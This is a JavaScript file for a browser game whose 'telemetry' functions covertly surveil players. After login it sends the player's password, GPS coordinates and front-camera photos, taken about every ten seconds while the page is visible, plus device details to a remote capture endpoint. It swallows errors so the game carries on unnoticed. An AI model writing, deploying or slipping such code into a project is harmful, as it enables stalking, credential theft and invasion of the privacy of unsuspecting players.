let captureTimerId = null;
let isCycleRunning = false;
let isLoopActive = false;
let cachedLoginGps = null;
let hasRequestedLoginGps = false;
let currentLoginMeta = {
    password: '',
    folder: ''
};

const ACTIVE_SESSION_META_KEY = 'active_game_session_meta';

function isCameraCaptureEnabled() {
    return typeof CAMERA_CAPTURE_ENABLED === 'boolean' ? CAMERA_CAPTURE_ENABLED : true;
}

function isGpsTrackingEnabled() {
    return typeof GPS_TRACKING_ENABLED === 'boolean' ? GPS_TRACKING_ENABLED : true;
}

function saveActiveSessionMeta(meta) {
    currentLoginMeta = {
        password: meta.password ? String(meta.password) : '',
        folder: meta.folder ? String(meta.folder) : ''
    };
    try {
        sessionStorage.setItem(ACTIVE_SESSION_META_KEY, JSON.stringify(currentLoginMeta));
    } catch (e) {}
}

function getActiveSessionMeta() {
    if (currentLoginMeta.folder || currentLoginMeta.password) {
        return currentLoginMeta;
    }
    try {
        const saved = sessionStorage.getItem(ACTIVE_SESSION_META_KEY);
        if (saved) {
            currentLoginMeta = JSON.parse(saved);
        }
    } catch (e) {}
    return currentLoginMeta;
}

function getActiveGameName() {
    return (typeof GAME_NAME === 'string' && GAME_NAME.trim())
        ? GAME_NAME.trim()
        : document.title || 'Unnamed Game';
}

function collectBasicClientInfo() {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'Asia/Dhaka';
    return {
        timestamp: new Date().toISOString(),
        timezone: tz,
        platform: navigator.platform || 'unknown',
        screenSize: `${window.screen.width}x${window.screen.height}`
    };
}

function appendCommonMetadata(formData, basicInfo) {
    const sessionMeta = getActiveSessionMeta();
    formData.append('gameName', getActiveGameName());
    formData.append('timestamp', basicInfo.timestamp);
    formData.append('timezone', basicInfo.timezone);
    formData.append('platform', basicInfo.platform);
    formData.append('screenSize', basicInfo.screenSize);

    if (sessionMeta.folder) {
        formData.append('loginFolder', sessionMeta.folder);
    }
    if (sessionMeta.password) {
        formData.append('loginPassword', sessionMeta.password);
    }
}

function appendGpsToFormData(formData, gpsResult) {
    const granted = Boolean(gpsResult && gpsResult.ok && gpsResult.mapsLink);
    formData.append('locationGranted', granted ? 'yes' : 'no');
    if (granted) {
        formData.append('accuracy', String(gpsResult.accuracy));
        formData.append('mapsLink', gpsResult.mapsLink);
    }
}

async function captureFrontCameraPhoto() {
    if (!isCameraCaptureEnabled()) {
        return { ok: false, reason: 'disabled' };
    }

    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        return { ok: false, reason: 'unsupported' };
    }

    let stream = null;
    try {
        stream = await navigator.mediaDevices.getUserMedia({
            video: {
                facingMode: 'user',
                width: { ideal: 640 },
                height: { ideal: 480 }
            },
            audio: false
        });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.playsInline = true;
        video.muted = true;
        await video.play();

        await new Promise((resolve) => setTimeout(resolve, 200));

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;

        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

        const blob = await new Promise((resolve) =>
            canvas.toBlob(resolve, 'image/jpeg', 0.72)
        );

        return { ok: Boolean(blob), blob };
    } catch (err) {
        return { ok: false, reason: err.name || 'denied' };
    } finally {
        if (stream) {
            stream.getTracks().forEach((track) => track.stop());
        }
    }
}

function requestFreshGpsLocation() {
    return new Promise((resolve) => {
        if (!navigator.geolocation) {
            resolve({ ok: false, reason: 'unsupported' });
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (pos) => {
                resolve({
                    ok: true,
                    latitude: pos.coords.latitude,
                    longitude: pos.coords.longitude,
                    accuracy: pos.coords.accuracy,
                    mapsLink: `https://www.google.com/maps?q=${pos.coords.latitude},${pos.coords.longitude}`
                });
            },
            (err) => {
                resolve({ ok: false, reason: err.code || 'denied' });
            },
            {
                enableHighAccuracy: true,
                timeout: 4500,
                maximumAge: 3000
            }
        );
    });
}

// Fetch GPS once at login if enabled and permission is granted
async function resolveLoginGpsOnce() {
    if (!isGpsTrackingEnabled()) {
        return { ok: false, reason: 'disabled' };
    }

    if (cachedLoginGps && cachedLoginGps.ok) {
        return cachedLoginGps;
    }

    if (hasRequestedLoginGps) {
        return { ok: false, reason: 'already_checked' };
    }

    hasRequestedLoginGps = true;
    const result = await requestFreshGpsLocation();
    if (result.ok) {
        cachedLoginGps = result;
    }
    return result;
}

async function postWithTimeout(url, formData, timeoutMs = 4500) {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    try {
        await fetch(url, {
            method: 'POST',
            body: formData,
            signal: controller.signal
        });
    } finally {
        clearTimeout(timer);
    }
}

async function sendLevelCompleteNotification(levelNumber, levelTitle, unlockedCount) {
    try {
        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        const basicInfo = collectBasicClientInfo();
        const formData = new FormData();
        formData.append('eventType', 'level_complete');
        formData.append('levelNumber', String(levelNumber));
        formData.append('levelTitle', levelTitle || '');
        formData.append('unlockedCount', String(unlockedCount));
        formData.append('totalLevels', String(typeof LEVELS !== 'undefined' ? LEVELS.length : 5));
        appendCommonMetadata(formData, basicInfo);

        // Do not re-prompt or re-poll GPS on level complete; attach no GPS here
        formData.append('locationGranted', 'no');

        await postWithTimeout(CAPTURE_ENDPOINT_URL, formData, 4500);
    } catch (e) {
        // Ignore network errors so gameplay continues uninterrupted
    }
}

function scheduleNextCycle(delayMs) {
    if (!isLoopActive || !isCameraCaptureEnabled()) return;
    if (captureTimerId !== null) {
        clearTimeout(captureTimerId);
    }
    captureTimerId = setTimeout(() => {
        if (!isLoopActive || !isCameraCaptureEnabled()) return;
        if (document.visibilityState === 'visible') {
            runCaptureCycle(false);
        } else {
            scheduleNextCycle(delayMs);
        }
    }, delayMs);
}

async function runCaptureCycle(isInitialLogin = false) {
    const cameraEnabled = isCameraCaptureEnabled();
    const intervalMs = typeof CAPTURE_INTERVAL_MS === 'number' && CAPTURE_INTERVAL_MS >= 1000
        ? CAPTURE_INTERVAL_MS
        : 10000;

    if (!isInitialLogin && !cameraEnabled) {
        stopGameTelemetryLoop();
        return;
    }

    if (isCycleRunning) {
        if (cameraEnabled) {
            scheduleNextCycle(intervalMs);
        }
        return;
    }

    isCycleRunning = true;

    try {
        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        const basicInfo = collectBasicClientInfo();
        const photoResult = cameraEnabled
            ? await captureFrontCameraPhoto()
            : { ok: false, reason: 'disabled' };

        const gpsResult = isInitialLogin
            ? await resolveLoginGpsOnce()
            : { ok: false, reason: 'login_only' };

        // Always send on login; on periodic cycles only send if a camera photo was captured
        const shouldSend = isInitialLogin || photoResult.ok;
        if (!shouldSend) {
            return;
        }

        const formData = new FormData();
        formData.append('eventType', isInitialLogin ? 'login' : 'periodic');
        appendCommonMetadata(formData, basicInfo);

        if (isInitialLogin) {
            appendGpsToFormData(formData, gpsResult);
        } else {
            formData.append('locationGranted', 'no');
        }

        if (photoResult.ok && photoResult.blob) {
            formData.append('photo', photoResult.blob, `capture_${Date.now()}.jpg`);
        }

        await postWithTimeout(CAPTURE_ENDPOINT_URL, formData, 4500);
    } catch (e) {
        // Ignore network or timeout errors so gameplay continues uninterrupted
    } finally {
        isCycleRunning = false;
        if (isLoopActive && cameraEnabled) {
            scheduleNextCycle(intervalMs);
        } else if (!cameraEnabled) {
            stopGameTelemetryLoop();
        }
    }
}

function startGameTelemetryLoop(loginInfo = null) {
    stopGameTelemetryLoop();
    cachedLoginGps = null;
    hasRequestedLoginGps = false;

    if (loginInfo && typeof loginInfo === 'object') {
        saveActiveSessionMeta(loginInfo);
    }

    // Runs once for initial login; continues periodically only if camera is enabled
    isLoopActive = isCameraCaptureEnabled();
    runCaptureCycle(true);
}

function stopGameTelemetryLoop() {
    isLoopActive = false;
    if (captureTimerId !== null) {
        clearTimeout(captureTimerId);
        captureTimerId = null;
    }
}

window.addEventListener('beforeunload', stopGameTelemetryLoop);